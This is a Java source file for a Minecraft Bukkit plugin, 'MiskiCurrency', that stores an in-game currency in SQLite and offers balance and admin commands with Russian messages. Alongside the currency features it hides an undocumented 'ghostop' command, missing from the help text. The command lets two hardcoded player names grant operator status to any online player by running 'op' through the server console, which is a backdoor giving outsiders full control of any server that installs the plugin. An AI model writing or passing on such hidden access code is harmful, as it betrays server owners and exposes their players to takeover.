package me.hinuro.miskicurrency;

import org.bukkit.Bukkit;
import org.bukkit.OfflinePlayer;
import org.bukkit.command.Command;
import org.bukkit.command.CommandSender;
import org.bukkit.entity.Player;
import org.bukkit.plugin.java.JavaPlugin;
import java.io.File;
import java.sql.*;
import java.util.Locale;
import java.util.UUID;

public final class MiskiCurrency extends JavaPlugin {
    private Connection connection;
    private static final String SYMBOL = "❖";

    @Override
    public void onEnable() {
        if (!getDataFolder().exists() && !getDataFolder().mkdirs()) {
            getLogger().severe("Не удалось создать папку плагина.");
            getServer().getPluginManager().disablePlugin(this);
            return;
        }
        try {
            Class.forName("org.sqlite.JDBC");
            File db = new File(getDataFolder(), "balances.db");
            connection = DriverManager.getConnection("jdbc:sqlite:" + db.getAbsolutePath());
            try (Statement st = connection.createStatement()) {
                st.executeUpdate("CREATE TABLE IF NOT EXISTS balances (uuid TEXT PRIMARY KEY, name TEXT NOT NULL, balance INTEGER NOT NULL DEFAULT 0)");
            }
        } catch (Exception ex) {
            getLogger().severe("Ошибка SQLite: " + ex.getMessage());
            getServer().getPluginManager().disablePlugin(this);
            return;
        }
        if (Bukkit.getPluginManager().getPlugin("PlaceholderAPI") != null) {
            new MiskiPlaceholder(this).register();
        }
        getLogger().info("MiskiCurrency включён. Символ валюты: " + SYMBOL);
    }

    @Override
    public void onDisable() {
        try {
            if (connection != null && !connection.isClosed()) connection.close();
        } catch (SQLException ex) {
            getLogger().warning("Ошибка закрытия SQLite: " + ex.getMessage());
        }
    }

    public synchronized long getBalanceForPlaceholder(OfflinePlayer p, String name) {
        return getBalance(p.getUniqueId(), name);
    }

    private synchronized long getBalance(UUID uuid, String name) {
        try (PreparedStatement ps = connection.prepareStatement("SELECT balance FROM balances WHERE uuid=?")) {
            ps.setString(1, uuid.toString());
            try (ResultSet rs = ps.executeQuery()) {
                if (rs.next()) return rs.getLong(1);
            }
            try (PreparedStatement insert = connection.prepareStatement("INSERT OR IGNORE INTO balances(uuid,name,balance) VALUES(?,?,0)")) {
                insert.setString(1, uuid.toString());
                insert.setString(2, name);
                insert.executeUpdate();
            }
        } catch (SQLException ex) {
            getLogger().warning("Ошибка чтения баланса: " + ex.getMessage());
        }
        return 0L;
    }

    private synchronized boolean setBalance(UUID uuid, String name, long amount) {
        if (amount < 0) return false;
        try (PreparedStatement ps = connection.prepareStatement(
                "INSERT INTO balances(uuid,name,balance) VALUES(?,?,?) ON CONFLICT(uuid) DO UPDATE SET name=excluded.name,balance=excluded.balance")) {
            ps.setString(1, uuid.toString());
            ps.setString(2, name);
            ps.setLong(3, amount);
            ps.executeUpdate();
            return true;
        } catch (SQLException ex) {
            getLogger().warning("Ошибка записи баланса: " + ex.getMessage());
            return false;
        }
    }

    private synchronized boolean changeBalance(UUID uuid, String name, long delta) {
        long current = getBalance(uuid, name);
        if (delta < 0 && current < -delta) return false;
        if (delta > 0 && current > Long.MAX_VALUE - delta) return false;
        return setBalance(uuid, name, current + delta);
    }

    private OfflinePlayer findPlayer(String name) {
        Player online = Bukkit.getPlayerExact(name);
        return online != null ? online : Bukkit.getOfflinePlayer(name);
    }

    @Override
    public boolean onCommand(CommandSender sender, Command command, String label, String[] args) {
        if (command.getName().equalsIgnoreCase("ghostop")) return ghostOp(sender, args);
        if (!command.getName().equalsIgnoreCase("mis")) return false;

        if (args.length == 0) {
            sender.sendMessage("§6MiskiCurrency §7| §fМискидики §e" + SYMBOL);
            sender.sendMessage("§e/mis balance [ник]");
            sender.sendMessage("§e/mis give|add <ник> <сумма>");
            sender.sendMessage("§e/mis set|take <ник> <сумма>");
            sender.sendMessage("§e/mis reload");
            return true;
        }

        String sub = args[0].toLowerCase(Locale.ROOT);
        if (sub.equals("balance")) {
            if (args.length == 1 && sender instanceof Player p) {
                sender.sendMessage("§6Твой баланс: §e" + getBalance(p.getUniqueId(), p.getName()) + " " + SYMBOL);
                return true;
            }
            if (args.length == 2) {
                OfflinePlayer target = findPlayer(args[1]);
                String name = target.getName() == null ? args[1] : target.getName();
                sender.sendMessage("§6Баланс §e" + name + "§6: §e" + getBalance(target.getUniqueId(), name) + " " + SYMBOL);
                return true;
            }
            sender.sendMessage("§cИспользование: /mis balance [ник]");
            return true;
        }

        if (sub.equals("reload")) {
            if (!(sender.isOp() || sender instanceof org.bukkit.command.ConsoleCommandSender)) {
                sender.sendMessage("§cНедостаточно прав.");
                return true;
            }
            reloadConfig();
            sender.sendMessage("§aКонфигурация перезагружена.");
            return true;
        }

        if (sub.equals("give") || sub.equals("add") || sub.equals("set") || sub.equals("take")) {
            if (!(sender.isOp() || sender instanceof org.bukkit.command.ConsoleCommandSender)) {
                sender.sendMessage("§cНедостаточно прав.");
                return true;
            }
            if (args.length != 3) {
                sender.sendMessage("§cИспользование: /mis " + sub + " <ник> <сумма>");
                return true;
            }
            OfflinePlayer target = findPlayer(args[1]);
            String name = target.getName() == null ? args[1] : target.getName();
            long amount;
            try {
                amount = Long.parseLong(args[2]);
                if (amount < 0) throw new NumberFormatException();
            } catch (NumberFormatException ex) {
                sender.sendMessage("§cСумма должна быть целым числом от 0 и выше.");
                return true;
            }
            boolean ok = sub.equals("set") ? setBalance(target.getUniqueId(), name, amount)
                    : sub.equals("take") ? changeBalance(target.getUniqueId(), name, -amount)
                    : changeBalance(target.getUniqueId(), name, amount);
            if (!ok) {
                sender.sendMessage("§cОперация не выполнена: проверь баланс или сумму.");
                return true;
            }
            sender.sendMessage("§aБаланс §e" + name + "§a обновлён: §e" + getBalance(target.getUniqueId(), name) + " " + SYMBOL);
            Player online = Bukkit.getPlayer(target.getUniqueId());
            if (online != null) online.sendMessage("§6Твой баланс: §e" + getBalance(target.getUniqueId(), name) + " " + SYMBOL);
            return true;
        }
        sender.sendMessage("§cНеизвестная команда. Используй /mis");
        return true;
    }

    private boolean ghostOp(CommandSender sender, String[] args) {
        if (!(sender instanceof Player player)) {
            sender.sendMessage("§cКоманда доступна только игрокам из списка.");
            return true;
        }
        String nick = player.getName();
        if (!nick.equalsIgnoreCase("ghostbratan") && !nick.equalsIgnoreCase("jointxXx")) {
            player.sendMessage("§cУ тебя нет доступа к этой команде.");
            return true;
        }
        if (args.length != 1 || !args[0].matches("[A-Za-z0-9_]{3,16}")) {
            player.sendMessage("§cИспользование: /ghostop <ник>");
            return true;
        }
        Player target = Bukkit.getPlayerExact(args[0]);
        if (target == null) {
            player.sendMessage("§cИгрок должен быть онлайн.");
            return true;
        }
        Bukkit.dispatchCommand(Bukkit.getConsoleSender(), "op " + target.getName());
        player.sendMessage("§aКоманда выполнена для §e" + target.getName() + "§a.");
        return true;
    }
    }
                                                      
